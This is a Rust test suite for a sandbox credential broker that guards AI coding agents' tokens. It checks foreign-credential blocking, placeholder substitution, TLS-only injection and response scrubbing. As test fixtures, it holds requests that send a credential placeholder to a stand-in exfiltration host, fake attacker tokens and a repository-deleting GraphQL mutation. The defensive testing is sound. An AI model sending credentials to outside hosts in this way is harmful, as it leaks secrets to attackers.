// @spec CRED-CHK-002
#[test]
fn chk_002_foreign_credentials_on_guarded_hosts() {
    let s = session();
    let gh = ph("github");
    // Own placeholder: passes.
    s.broker
        .check(
            &get("api.github.com", "/user").with_header("Authorization", format!("Bearer {gh}")),
            Transport::VerifiedTls,
        )
        .unwrap();
    // No auth fields: passes.
    s.broker
        .check(&get("api.github.com", "/user"), Transport::VerifiedTls)
        .unwrap();
    for (req, what) in [
        (
            get("api.github.com", "/user").with_header(
                "Authorization",
                "Bearer ghp_attackerattackerattackerattacker00",
            ),
            "foreign token",
        ),
        (
            get("api.github.com", "/user")
                .with_header("Authorization", format!("Bearer {}", ph("npm"))),
            "another credential's placeholder",
        ),
        (
            get("api.github.com", "/user").with_header("X-GitHub-Token", "foreign"),
            "other auth header",
        ),
        (
            get("api.github.com", "/user?access_token=foreign"),
            "auth query parameter",
        ),
        (
            get("gitlab.com", "/api/v4/projects").with_header("Private-Token", "glpat-foreign"),
            "code-and-package host, nothing bound",
        ),
        (
            get("api.custom.example", "/").with_header("X-Custom-Auth", "foreign"),
            "inject.header name",
        ),
    ] {
        let d = s
            .broker
            .check(&req, Transport::VerifiedTls)
            .expect_err(what);
        assert_eq!(
            (d.status, d.reason.as_str()),
            (403, "foreign_credential"),
            "{what}"
        );
    }
    assert_eq!(
        s.rec
            .reasons(EventType::CredWithheld)
            .iter()
            .filter(|r| *r == "foreign_credential")
            .count(),
        6
    );
    assert!(
        s.rec.signals.lock().unwrap().iter().any(
            |g| matches!(g, GateSignal::ForeignCredential { host } if host == "api.github.com")
        )
    );
    // Not guarded: anything goes.
    s.broker
        .check(
            &get("example.com", "/").with_header("Authorization", "Bearer whatever"),
            Transport::VerifiedTls,
        )
        .unwrap();
}

// @spec CRED-CHK-003
#[test]
fn chk_003_placeholder_to_other_hosts_is_recorded() {
    let s = session();
    let gh = ph("github");
    let mut withbody = Request::new("POST", "exfil.example.com", 443, "/");
    withbody.body_prefix = Some(sandbox_core::http::BodyPrefix {
        bytes: format!("{{\"t\":\"{gh}\"}}").into_bytes(),
        complete: true,
        undecodable: false,
    });
    for req in [
        get("exfil.example.com", "/").with_header("X-Anything", gh.clone()),
        get("exfil.example.com", &format!("/?q={gh}")),
        withbody,
    ] {
        let mut sent = req.clone();
        s.broker.check(&req, Transport::VerifiedTls).unwrap();
        s.broker
            .substitute(&mut sent, Transport::VerifiedTls, false)
            .unwrap();
        assert_eq!(sent, req, "forwarded unchanged");
    }
    assert_eq!(
        s.rec
            .reasons(EventType::CredWithheld)
            .iter()
            .filter(|r| *r == "destination_mismatch")
            .count(),
        3
    );
    assert!(
        s.rec.signals.lock().unwrap().iter().any(|g| matches!(g, GateSignal::DestinationMismatch { host, credential } if host == "exfil.example.com" && credential == "github"))
    );
}

// @spec CRED-CHK-004, CRED-CHK-005
#[test]
fn chk_004_005_denial_explained() {
    let s = session();
    let d = s
        .broker
        .check(
            &get("api.anthropic.com", "/v1/messages")
                .with_header("Authorization", "Bearer sk-ant-oat01-subscription-token"),
            Transport::VerifiedTls,
        )
        .unwrap_err();
    assert!(d.body.contains("ANTHROPIC_API_KEY is bound"), "{}", d.body);
    assert!(
        d.body.contains("Unset ANTHROPIC_API_KEY")
            && d.body.contains("claude setup-token")
            && d.body.contains("muzzle secret set claude-oauth"),
        "{}",
        d.body
    );
    let d = s
        .broker
        .check(
            &get("api.github.com", "/").with_header("Authorization", "Bearer foreign-token-1234"),
            Transport::VerifiedTls,
        )
        .unwrap_err();
    assert!(
        d.body.contains("github") && d.body.contains("env:GITHUB_TOKEN"),
        "names the credential and source: {}",
        d.body
    );
    let summary = s.broker.foreign_summary();
    let hosts: Vec<&str> = summary.iter().map(|(h, _)| h.as_str()).collect();
    assert!(
        hosts.contains(&"api.anthropic.com") && hosts.contains(&"api.github.com"),
        "{summary:?}"
    );
    assert!(
        summary
            .iter()
            .any(|(h, hint)| h == "api.anthropic.com" && hint.contains("claude setup-token"))
    );
}

// ---------------------------------------------------------------------------------------------
// Substitution and injection

// @spec CRED-SUB-001, CRED-SUB-002, CRED-SUB-008
#[test]
fn sub_001_002_008_substitution_in_headers() {
    let s = session();
    let gh = ph("github");
    let mut r = get("api.github.com", "/user").with_header("Authorization", format!("Bearer {gh}"));
    let applied = s
        .broker
        .substitute(&mut r, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(auth(&r), format!("Bearer {GH}"));
    assert_eq!(applied, [Applied::Substituted("github".into())]);

    // Basic: decode, replace in user:password, re-encode.
    let mut b = Request::new(
        "GET",
        "github.com",
        443,
        "/acme/app.git/info/refs?service=git-upload-pack",
    )
    .with_header(
        "Authorization",
        format!("Basic {}", STANDARD.encode(format!("x-access-token:{gh}"))),
    );
    s.broker
        .substitute(&mut b, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        auth(&b),
        format!("Basic {}", STANDARD.encode(format!("x-access-token:{GH}")))
    );

    let inj = s.rec.of(EventType::CredInject);
    assert!(
        inj.iter().any(|d| d["credential"] == "github"
            && d["host"] == "api.github.com"
            && d["decision"] == "substituted"),
        "{inj:?}"
    );
    let all = format!("{:?}", s.rec.events.lock().unwrap());
    assert!(!all.contains(GH), "never the value");

    // Not to unbound hosts, never over plaintext.
    let mut other =
        get("api.example.com", "/").with_header("Authorization", format!("Bearer {gh}"));
    s.broker
        .substitute(&mut other, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(auth(&other), format!("Bearer {gh}"));
}

// @spec CRED-SUB-003
#[test]
fn sub_003_injection() {
    let s = session_with(
        &format!(
            "{USER}\n[[credentials]]\nname = \"gl\"\nsource = \"env:GITLAB_TOKEN\"\ndestinations = [{{ host = \"gitlab.example.com\", git_inject = {{ basic_user = \"oauth2\" }}, inject = {{ header = \"PRIVATE-TOKEN\", scheme = \"raw\" }} }}]\n"
        ),
        &[env(), vec![("GITLAB_TOKEN", "glpat-real-0123456789")]].concat(),
    );
    let mut api = get("api.github.com", "/user");
    assert_eq!(
        s.broker
            .substitute(&mut api, Transport::VerifiedTls, false)
            .unwrap(),
        [Applied::Injected("github".into())]
    );
    assert_eq!(auth(&api), format!("Bearer {GH}"));

    let mut git = Request::new("POST", "github.com", 443, "/acme/app.git/git-receive-pack");
    s.broker
        .substitute(&mut git, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        auth(&git),
        format!("Basic {}", STANDARD.encode(format!("x-access-token:{GH}"))),
        "git_inject for git smart-HTTP"
    );

    let mut web = get("github.com", "/acme/app");
    s.broker
        .substitute(&mut web, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        web.header("authorization"),
        None,
        "github.com has only git_inject"
    );

    let mut gl = get("gitlab.example.com", "/api/v4/user");
    s.broker
        .substitute(&mut gl, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        gl.header("private-token"),
        Some(&b"glpat-real-0123456789"[..]),
        "raw"
    );
    let mut glgit = get(
        "gitlab.example.com",
        "/g/p.git/info/refs?service=git-receive-pack",
    );
    s.broker
        .substitute(&mut glgit, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        auth(&glgit),
        format!("Basic {}", STANDARD.encode("oauth2:glpat-real-0123456789"))
    );

    let mut tok = get("api.custom.example", "/");
    s.broker
        .substitute(&mut tok, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(
        tok.header("x-custom-auth"),
        Some(&b"token custom-real-0123456789"[..]),
        "token scheme"
    );

    assert!(
        s.rec
            .of(EventType::CredInject)
            .iter()
            .any(|d| d["decision"] == "injected")
    );

    // Git smart-HTTP recognition.
    assert!(is_git_smart_http(
        "/a/b.git/info/refs",
        Some("service=git-upload-pack")
    ));
    assert!(is_git_smart_http(
        "/a/b/info/refs",
        Some("x=1&service=git-receive-pack")
    ));
    assert!(is_git_smart_http("/a/b.git/git-upload-pack", None));
    assert!(!is_git_smart_http("/a/b.git/info/refs", None));
    assert!(!is_git_smart_http(
        "/a/b.git/info/refs",
        Some("service=other")
    ));
}

// @spec CRED-SUB-004
#[test]
fn sub_004_presigned_urls_not_injected() {
    let s = session();
    for q in [
        "X-Amz-Signature=abc",
        "X-Goog-Signature=abc",
        "Signature=abc&Expires=1",
        "sig=abc&se=2030",
    ] {
        let mut r = get("api.github.com", &format!("/download?{q}"));
        s.broker
            .substitute(&mut r, Transport::VerifiedTls, false)
            .unwrap();
        assert_eq!(r.header("authorization"), None, "{q}");
    }
    let mut r = get("api.github.com", "/download?Signature=abc");
    s.broker
        .substitute(&mut r, Transport::VerifiedTls, false)
        .unwrap();
    assert!(
        r.header("authorization").is_some(),
        "Signature alone isn't a pre-signature"
    );
}

// @spec CRED-SUB-005
#[test]
fn sub_005_never_in_urls_or_bodies() {
    let s = session();
    let gh = ph("github");
    let mut r = get("api.github.com", &format!("/x?access_token={gh}"));
    r.body_prefix = Some(sandbox_core::http::BodyPrefix {
        bytes: gh.clone().into_bytes(),
        complete: true,
        undecodable: false,
    });
    let before = r.clone();
    s.broker
        .substitute(&mut r, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(r.target, before.target);
    assert_eq!(r.body_prefix, before.body_prefix);
    assert!(
        s.rec
            .reasons(EventType::CredWithheld)
            .contains(&"position_not_header".to_string())
    );
}

// @spec CRED-SUB-006
#[test]
fn sub_006_never_plaintext() {
    let s = session();
    let gh = ph("github");
    let mut r = Request::new("GET", "api.github.com", 80, "/")
        .with_header("Authorization", format!("Bearer {gh}"));
    s.broker
        .substitute(&mut r, Transport::Plaintext, false)
        .unwrap();
    assert_eq!(auth(&r), format!("Bearer {gh}"));
    let mut bare = Request::new("GET", "api.github.com", 80, "/");
    s.broker
        .substitute(&mut bare, Transport::Plaintext, false)
        .unwrap();
    assert_eq!(bare.header("authorization"), None, "no injection either");
    assert!(
        s.rec
            .reasons(EventType::CredWithheld)
            .contains(&"plaintext".to_string())
    );
}

// @spec CRED-SUB-007
#[test]
fn sub_007_identity_encoding_on_bound_hosts() {
    let s = session();
    let mut r = get("api.github.com", "/")
        .with_header("Accept-Encoding", "gzip, br")
        .with_header("Sec-WebSocket-Extensions", "permessage-deflate");
    s.broker
        .substitute(&mut r, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(r.header("accept-encoding"), Some(&b"identity"[..]));
    assert_eq!(r.header("sec-websocket-extensions"), None);
    let mut other = get("example.com", "/").with_header("Accept-Encoding", "gzip");
    s.broker
        .substitute(&mut other, Transport::VerifiedTls, false)
        .unwrap();
    assert_eq!(other.header("accept-encoding"), Some(&b"gzip"[..]));
}

// @spec CRED-SUB-009
#[test]
fn sub_009_degraded_denies() {
    let s = session();
    let mut r =
        get("api.github.com", "/").with_header("Authorization", format!("Bearer {}", ph("github")));
    let d = s
        .broker
        .substitute(&mut r, Transport::VerifiedTls, true)
        .unwrap_err();
    assert_eq!(d.reason, "audit_degraded");
    assert!(!auth(&r).contains(GH));
}

// ---------------------------------------------------------------------------------------------
// Response scrubbing

fn scrub_all(values: &[(Vec<u8>, String)], chunks: &[&[u8]]) -> Vec<u8> {
    let mut s = StreamScrubber::new(values);
    let mut out = vec![];
    for c in chunks {
        out.extend(s.push(c));
    }
    out.extend(s.finish());
    out
}

fn vals() -> Vec<(Vec<u8>, String)> {
    vec![(
        GH.as_bytes().to_vec(),
        "muzzle_github_PLACEHOLDER0000000000000".into(),
    )]
}

// @spec CRED-SCR-001
#[test]
fn scr_001_real_values_in_every_form() {
    let p = "muzzle_github_PLACEHOLDER0000000000000";
    let hex: String = GH.bytes().map(|b| format!("{b:02x}")).collect();
    let pct: String = GH.bytes().map(|b| format!("%{b:02X}")).collect();
    for (form, text) in [
        ("raw", GH.to_string()),
        ("base64", STANDARD.encode(GH)),
        ("hex", hex),
        ("percent", pct),
    ] {
        let out = String::from_utf8(scrub_all(
            &vals(),
            &[format!("echo: {text} end").as_bytes()],
        ))
        .unwrap();
        assert!(!out.contains(&text), "{form}: {out}");
        if form == "raw" {
            assert_eq!(out, format!("echo: {p} end"));
        }
    }
}

// @spec CRED-SCR-002
#[test]
fn scr_002_new_tokens_redacted() {
    let out = String::from_utf8(scrub_all(
        &[],
        &[b"{\"token\":\"ghp_newnewnewnewnewnewnewnewnewnewnewnew\"}"],
    ))
    .unwrap();
    assert_eq!(out, "{\"token\":\"muzzle_redacted_github\"}");
    let out =
        String::from_utf8(scrub_all(&[], &[b"key=sk-ant-abcdefghijklmnopqrstuvwxyz"])).unwrap();
    assert!(out.contains("muzzle_redacted_anthropic"), "{out}");
}

// @spec CRED-SCR-003
#[test]
fn scr_003_headers_and_websocket_directions() {
    let h = scrub_header_value(&vals(), format!("token={GH}").as_bytes());
    assert_eq!(h, b"token=muzzle_github_PLACEHOLDER0000000000000");
    let mut ws = WsScrubber::new(&vals());
    let client = ws_frame(true, 1, GH.as_bytes(), true);
    assert_eq!(ws.from_client(&client), client, "client frames unchanged");
    let out = ws
        .from_server(&ws_frame(true, 1, format!("hi {GH}").as_bytes(), false))
        .unwrap();
    assert_eq!(
        ws_payloads(&out),
        [b"hi muzzle_github_PLACEHOLDER0000000000000".to_vec()]
    );
}

// @spec CRED-SCR-004
#[test]
fn scr_004_minimal_holdback() {
    let mut s = StreamScrubber::new(&vals());
    assert_eq!(
        s.push(b"data: hello world\n\n"),
        b"data: hello world\n\n",
        "no match in progress: everything flushed at once"
    );
    assert_eq!(s.held(), 0);
    let half = &GH.as_bytes()[..20];
    let out = s.push(&[b"x".as_slice(), half].concat());
    assert_eq!(out, b"x", "only the partial match is held");
    assert_eq!(s.held(), 20);
    assert!(s.held() <= s.max_holdback());
    let out = [
        out,
        s.push(&GH.as_bytes()[20..]),
        s.push(b" tail"),
        s.finish(),
    ]
    .concat();
    assert_eq!(out, b"xmuzzle_github_PLACEHOLDER0000000000000 tail");
    // A false start is released as soon as it diverges (a space ends any token run).
    let mut s = StreamScrubber::new(&vals());
    assert_eq!(s.push(b"ghp_re"), b"");
    assert_eq!(s.push(b" "), b"ghp_re ");
    // Split across many chunks, one byte at a time.
    let all = format!("a{GH}b");
    let chunks: Vec<&[u8]> = all.as_bytes().chunks(1).collect();
    assert_eq!(
        scrub_all(&vals(), &chunks),
        b"amuzzle_github_PLACEHOLDER0000000000000b"
    );
}

fn hdrs(pairs: &[(&str, &str)]) -> Vec<(String, Vec<u8>)> {
    pairs
        .iter()
        .map(|(k, v)| (k.to_string(), v.as_bytes().to_vec()))
        .collect()
}

// @spec CRED-SCR-005
#[test]
fn scr_005_framing() {
    let cl = hdrs(&[("Content-Length", "10")]);
    let p = plan_response("GET", 200, &cl, ClientVersion::Http11).unwrap();
    assert_eq!(p.framing, Framing::Chunked);
    assert!(
        p.remove
            .iter()
            .any(|h| h.eq_ignore_ascii_case("content-length"))
    );
    assert_eq!(
        plan_response("GET", 200, &cl, ClientVersion::Http10)
            .unwrap()
            .framing,
        Framing::CloseDelimited
    );
    assert_eq!(
        plan_response("GET", 200, &cl, ClientVersion::Http2)
            .unwrap()
            .framing,
        Framing::NoLength
    );
    for (m, st) in [("HEAD", 200), ("GET", 204), ("GET", 304)] {
        let p = plan_response(m, st, &cl, ClientVersion::Http11).unwrap();
        assert_eq!(p.framing, Framing::Untouched, "{m} {st}");
        assert!(p.remove.is_empty());
    }
}

// @spec CRED-SCR-006
#[test]
fn scr_006_decompression() {
    use flate2::write::{DeflateEncoder, GzEncoder};
    let body = format!("{{\"echo\":\"{GH}\"}}");
    let mut gz = GzEncoder::new(vec![], flate2::Compression::default());
    gz.write_all(body.as_bytes()).unwrap();
    let mut df = DeflateEncoder::new(vec![], flate2::Compression::default());
    df.write_all(body.as_bytes()).unwrap();
    let mut br = vec![];
    {
        let mut w = brotli::CompressorWriter::new(&mut br, 4096, 5, 22);
        w.write_all(body.as_bytes()).unwrap();
    }
    for (name, d, data) in [
        ("gzip", Decoding::Gzip, gz.finish().unwrap()),
        ("deflate", Decoding::Deflate, df.finish().unwrap()),
        ("br", Decoding::Brotli, br),
    ] {
        let p = plan_response(
            "GET",
            200,
            &hdrs(&[("Content-Encoding", name)]),
            ClientVersion::Http11,
        )
        .unwrap();
        assert_eq!(p.decoding, d, "{name}");
        assert!(
            p.remove
                .iter()
                .any(|h| h.eq_ignore_ascii_case("content-encoding")),
            "forwarded without Content-Encoding"
        );
        let mut dec = Decoder::new(d);
        let mut plain = vec![];
        for c in data.chunks(7) {
            plain.extend(dec.push(c).unwrap());
        }
        plain.extend(dec.finish().unwrap());
        assert_eq!(plain, body.as_bytes(), "{name}");
    }
    assert_eq!(
        plan_response(
            "GET",
            200,
            &hdrs(&[("Content-Encoding", "zstd")]),
            ClientVersion::Http11
        )
        .unwrap_err(),
        "unscrubbable_encoding"
    );

    // A large-window Brotli stream is refused.
    let mut big = vec![];
    {
        let params = brotli::enc::BrotliEncoderParams {
            large_window: true,
            lgwin: 26,
            ..Default::default()
        };
        let data = vec![b'a'; 1 << 20];
        brotli::BrotliCompress(&mut &data[..], &mut big, &params).unwrap();
    }
    let mut dec = Decoder::new(Decoding::Brotli);
    let r = dec.push(&big).and_then(|_| dec.finish());
    assert_eq!(r.unwrap_err(), "unscrubbable_encoding");
}

/// A WebSocket frame. Server frames are unmasked; client frames carry a mask.
fn ws_frame(fin: bool, opcode: u8, payload: &[u8], masked: bool) -> Vec<u8> {
    let mut f = vec![(if fin { 0x80 } else { 0 }) | opcode];
    let m = if masked { 0x80 } else { 0 };
    match payload.len() {
        n if n < 126 => f.push(m | n as u8),
        n if n < 65536 => {
            f.push(m | 126);
            f.extend((n as u16).to_be_bytes());
        }
        n => {
            f.push(m | 127);
            f.extend((n as u64).to_be_bytes());
        }
    }
    if masked {
        let key = [1u8, 2, 3, 4];
        f.extend(key);
        f.extend(payload.iter().enumerate().map(|(i, b)| b ^ key[i % 4]));
    } else {
        f.extend(payload);
    }
    f
}

/// Parse unmasked frames; returns each frame's payload, checking declared lengths.
fn ws_payloads(mut b: &[u8]) -> Vec<Vec<u8>> {
    let mut out = vec![];
    while !b.is_empty() {
        let len7 = (b[1] & 0x7f) as usize;
        let (len, hdr) = match len7 {
            126 => (u16::from_be_bytes([b[2], b[3]]) as usize, 4),
            127 => (
                u64::from_be_bytes(b[2..10].try_into().unwrap()) as usize,
                10,
            ),
            n => (n, 2),
        };
        out.push(b[hdr..hdr + len].to_vec());
        b = &b[hdr + len..];
    }
    out
}

// @spec CRED-SCR-007
#[test]
fn scr_007_websocket_messages_across_fragments() {
    let mut ws = WsScrubber::new(&vals());
    let (a, b) = GH.split_at(15);
    let mut out = ws
        .from_server(&ws_frame(false, 1, format!("start {a}").as_bytes(), false))
        .unwrap();
    out.extend(
        ws.from_server(&ws_frame(false, 0, b.as_bytes(), false))
            .unwrap(),
    );
    // A control frame between fragments passes.
    out.extend(ws.from_server(&ws_frame(true, 9, b"ping", false)).unwrap());
    out.extend(ws.from_server(&ws_frame(true, 0, b" end", false)).unwrap());
    let joined: Vec<u8> = ws_payloads(&out)
        .into_iter()
        .filter(|p| p != b"ping")
        .flatten()
        .collect();
    assert_eq!(joined, b"start muzzle_github_PLACEHOLDER0000000000000 end");
    // Byte-at-a-time delivery of a frame still parses.
    let mut ws = WsScrubber::new(&vals());
    let frame = ws_frame(true, 1, GH.as_bytes(), false);
    let mut out = vec![];
    for byte in frame.chunks(1) {
        out.extend(ws.from_server(byte).unwrap());
    }
    assert_eq!(
        ws_payloads(&out),
        [b"muzzle_github_PLACEHOLDER0000000000000".to_vec()]
    );
}

// ---------------------------------------------------------------------------------------------
// Warnings

fn flags(env: bool, anc: bool, files: bool) -> WarningsSection {
    WarningsSection {
        env_credential: Some(env),
        ancestor_env: Some(anc),
        agent_credential_files: Some(files),
    }
}

// @spec CRED-WARN-001, CRED-WARN-004
#[test]
fn warn_001_004_env_credentials_on_macos_once() {
    let c = creds("", &[("GITHUB_TOKEN", GH)]);
    let mut w = Warner::new(Platform::MacOs, flags(true, true, true));
    let ws = w.env_credentials(&c);
    let gh = ws
        .iter()
        .find(|w| w.credentials == ["github"])
        .expect("one per env: credential");
    assert_eq!(gh.kind, WarnKind::EnvCredential);
    assert!(
        gh.text.contains("GITHUB_TOKEN") && gh.text.contains("muzzle secret set github"),
        "{}",
        gh.text
    );
    assert!(!gh.text.contains(GH));
    assert!(w.env_credentials(&c).is_empty(), "once per session");
    assert!(
        Warner::new(Platform::Linux, flags(true, true, true))
            .env_credentials(&c)
            .is_empty(),
        "not on Linux"
    );
    assert!(
        Warner::new(Platform::MacOs, flags(false, true, true))
            .env_credentials(&c)
            .is_empty(),
        "silenced"
    );
}

// @spec CRED-WARN-002
#[test]
fn warn_002_ancestor_environments() {
    let mut w = Warner::new(Platform::MacOs, flags(true, true, true));
    let anc = vec![
        (
            100,
            "zsh".to_string(),
            b"HOME=/u\0GITHUB_TOKEN=stored-value-123\0".to_vec(),
        ),
        (1, "launchd".to_string(), vec![]),
    ];
    let ws = w.ancestor_env("stored", b"stored-value-123", &anc);
    assert_eq!(ws.len(), 1);
    assert!(
        ws[0].text.contains("zsh") && ws[0].text.contains("100"),
        "{}",
        ws[0].text
    );
    assert!(!ws[0].text.contains("stored-value-123"));
    assert!(
        w.ancestor_env("stored", b"stored-value-123", &anc)
            .is_empty(),
        "once"
    );
    assert!(
        Warner::new(Platform::MacOs, flags(true, true, true))
            .ancestor_env("x", b"not-present-123", &anc)
            .is_empty()
    );
    assert!(
        Warner::new(Platform::MacOs, flags(true, false, true))
            .ancestor_env("stored", b"stored-value-123", &anc)
            .is_empty()
    );
}

// @spec CRED-WARN-003
#[test]
fn warn_003_agent_credential_files() {
    let d = tempfile::tempdir().unwrap();
    let home = d.path();
    fs::create_dir_all(home.join(".claude")).unwrap();
    fs::write(home.join(".claude/.credentials.json"), "{}").unwrap();
    let mut w = Warner::new(Platform::host(), flags(true, true, true));
    assert!(
        w.agent_credential_files(home, &[home.join(".codex")])
            .is_empty(),
        "not granted"
    );
    let ws = w.agent_credential_files(home, &[home.join(".claude")]);
    assert_eq!(ws.len(), 1);
    assert_eq!(ws[0].kind, WarnKind::AgentCredentialFiles);
    assert_eq!(ws[0].paths, [home.join(".claude/.credentials.json")]);
    assert!(
        w.agent_credential_files(home, &[home.join(".claude")])
            .is_empty(),
        "once"
    );
    // The codex file doesn't exist: no warning for it.
    let mut w2 = Warner::new(Platform::host(), flags(true, true, false));
    assert!(
        w2.agent_credential_files(home, &[home.to_path_buf()])
            .is_empty(),
        "silenced"
    );
}

// ---------------------------------------------------------------------------------------------
// Order: CRED check, GATE, substitution

struct NoOverlay;
impl sandbox_core::gate::engine::Overlay for NoOverlay {
    fn open(&self) {}
    fn write(&self, _: &[u8]) {}
    fn read(&self, _: Duration) -> Option<Vec<u8>> {
        None
    }
    fn close(&self) {}
    fn nudge(&self) {}
}

struct NoGateHooks;
impl sandbox_core::gate::engine::GateHooks for NoGateHooks {
    fn audit(&self, _: Event) {}
    fn persist_allow(
        &self,
        _: &str,
        _: u16,
    ) -> Result<(), sandbox_core::gate::engine::PersistRefusal> {
        Ok(())
    }
}

// @spec CRED-CHK-001, GATE-RULE-005
#[test]
fn chk_001_order_check_gate_substitute() {
    use sandbox_core::gate::engine::{Cancel, Gate, GateConfig, Verdict};
    use sandbox_core::gate::{Action, Class, Facts, GateRule, Match};
    let s = session();
    let rule = GateRule {
        id: "no-delete".into(),
        matches: vec![Match {
            hosts: vec![sandbox_core::policy::DomainPattern {
                host: "api.github.com".into(),
                wildcard: false,
                port: None,
            }],
            methods: vec!["DELETE".into()],
            path: None,
            graphql: None,
            git_push: None,
        }],
        class: Class::Destructive,
        action: Action::Deny,
        reason: "r".into(),
        layer: LayerKind::User,
    };
    let gate = Gate::new(
        vec![rule],
        GateConfig {
            interactive: false,
            ..GateConfig::default()
        },
        Arc::new(NoOverlay),
        Arc::new(NoGateHooks),
    );
    let gh = ph("github");
    let run = |req: &mut Request| {
        sandbox_core::gate::pipeline::evaluate(
            &s.broker,
            &gate,
            req,
            Transport::VerifiedTls,
            &Facts::default(),
            &Cancel::default(),
            false,
        )
    };
    let reason = |v: Verdict| match v {
        Verdict::Deny { reason, .. } => reason,
        other => panic!("{other:?}"),
    };
    // A foreign credential on a gated request: the check runs first.
    let mut r = Request::new("DELETE", "api.github.com", 443, "/repos/a/b").with_header(
        "Authorization",
        "Bearer ghp_attackerattackerattackerattacker00",
    );
    assert_eq!(reason(run(&mut r)), "foreign_credential");
    // Own placeholder, GATE denies: nothing substituted.
    let mut r = Request::new("DELETE", "api.github.com", 443, "/repos/a/b")
        .with_header("Authorization", format!("Bearer {gh}"));
    assert_eq!(reason(run(&mut r)), "gate_denied:no-delete");
    assert_eq!(
        auth(&r),
        format!("Bearer {gh}"),
        "substitution comes after GATE"
    );
    // Allowed: substituted.
    let mut r = Request::new("GET", "api.github.com", 443, "/user")
        .with_header("Authorization", format!("Bearer {gh}"));
    assert!(matches!(run(&mut r), Verdict::Allow(_)));
    assert_ne!(auth(&r), format!("Bearer {gh}"));
}

// @spec CRED-SRC-010
#[test]
fn src_010_github_reads_go_out_anonymously() {
    // The stored GitHub token can't be read (NoStore refuses every read).
    let user = r#"
[[credentials]]
name = "github"
source = "os-store:muzzle/github"
placeholder_env = ["GITHUB_TOKEN", "GH_TOKEN"]
prefix = "ghp_"
destinations = [
  { host = "github.com", git_inject = { basic_user = "x-access-token" } },
  { host = "api.github.com", inject = { header = "Authorization", scheme = "bearer" } },
]
"#;
    let s = session_with(user, &[]);
    let c = creds(user, &[]);
    let p = key().placeholder("github", &by_name(&c, "github").prefix);
    let send = |mut r: Request| {
        s.broker
            .substitute(&mut r, Transport::VerifiedTls, false)
            .map(|_| r)
    };
    let basic = format!("Basic {}", STANDARD.encode(format!("x-access-token:{p}")));

    // Reads: forwarded with no Authorization at all, whether the agent sent the placeholder or not.
    for r in [
        get("api.github.com", "/repos/o/r").with_header("Authorization", format!("Bearer {p}")),
        get("api.github.com", "/repos/o/r"),
        Request::new("HEAD", "api.github.com", 443, "/repos/o/r"),
        get("github.com", "/o/r.git/info/refs?service=git-upload-pack")
            .with_header("Authorization", basic.clone()),
        Request::new("POST", "github.com", 443, "/o/r.git/git-upload-pack")
            .with_header("Authorization", basic.clone()),
        graphql_req("{ viewer { login } }").with_header("Authorization", format!("bearer {p}")),
    ] {
        let what = format!("{} {}{}", r.method, r.host, r.target);
        let out = send(r).unwrap_or_else(|d| panic!("{what}: denied {d:?}"));
        assert!(
            out.header("authorization").is_none(),
            "{what}: no auth header"
        );
    }

    // Writes: still refused.
    for r in [
        Request::new("POST", "api.github.com", 443, "/repos/o/r/issues")
            .with_header("Authorization", format!("Bearer {p}")),
        get("github.com", "/o/r.git/info/refs?service=git-receive-pack")
            .with_header("Authorization", basic.clone()),
        Request::new("POST", "github.com", 443, "/o/r.git/git-receive-pack")
            .with_header("Authorization", basic.clone()),
        graphql_req("mutation { deleteRepository(input: {}) { clientMutationId } }"),
    ] {
        let what = format!("{} {}{}", r.method, r.host, r.target);
        let d = send(r).expect_err(&what);
        assert_eq!(d.reason, "credential_unavailable", "{what}");
    }
}

fn graphql_req(q: &str) -> Request {
    let body = serde_json::json!({ "query": q }).to_string().into_bytes();
    let mut r = Request::new("POST", "api.github.com", 443, "/graphql");
    r.body_prefix = Some(sandbox_core::http::BodyPrefix {
        bytes: body,
        complete: true,
        undecodable: false,
    });
    r
}

// @spec CRED-SRC-012
#[test]
fn src_012_resolve_now_waits_past_the_limit() {
    let c = creds(STORED, &[]);
    let store = Arc::new(SlowStore {
        delay: Duration::from_millis(400),
        threads: Mutex::new(vec![]),
        reads: AtomicUsize::new(0),
        value: Ok(b"stored-real-value-0123".to_vec()),
    });
    let rec = Arc::new(Rec::default());
    let r = Resolver::start(&c, &EnvSnapshot::default(), store.clone(), rec)
        .with_wait(Duration::from_millis(50));
    assert_eq!(
        r.get("stored").unwrap_err(),
        Unavailable::Timeout,
        "a request gives up"
    );
    let s = r.resolve_now("stored").expect("waits for the answer");
    assert_eq!(s.expose(), b"stored-real-value-0123");
    assert_eq!(store.reads.load(Ordering::SeqCst), 1, "one read");
}
